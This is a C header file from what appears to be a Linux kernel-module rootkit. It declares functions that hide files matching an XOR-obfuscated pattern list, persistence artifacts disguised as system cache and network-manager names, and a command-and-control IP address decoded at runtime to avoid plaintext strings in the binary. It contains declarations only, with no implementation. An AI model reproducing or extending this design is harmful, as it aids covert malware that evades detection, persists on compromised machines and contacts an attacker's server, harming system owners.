#ifndef HIDING_FILES_DEF_H
#define HIDING_FILES_DEF_H

#include <linux/types.h>

/* XOR-obfuscated pattern list — decoded at init by nch_decode_patterns().
 * NULL-terminated. */
extern const char *nch_patterns[];
void nch_decode_patterns(void);

/* Persistence artifact names, decoded lazily by the kernel module. */
const char *nch_paf_0(void);   /* .cache_sysdata    */
const char *nch_paf_1(void);   /* .cache_helper     */
const char *nch_paf_2(void);   /* zz-system-cache   */
const char *nch_paf_3(void);   /* 59-blk-cache-sync */
const char *nch_paf_4(void);   /* 59-blk-cache.sh   */
const char *nch_paf_5(void);   /* zz-netcore        */
const char *nch_paf_6(void);   /* kmod-net-mgr      */
bool nch_is_artifact_name(const char *name);
bool nch_should_hide_name(const char *name);
bool nch_zz_netcore_visible(void);
bool nch_is_zz_netcore(const char *name);

/* C2 IPv4 string decoded at runtime (no plaintext literal in .rodata). */
const char *nch_c2_ip(void);

#endif
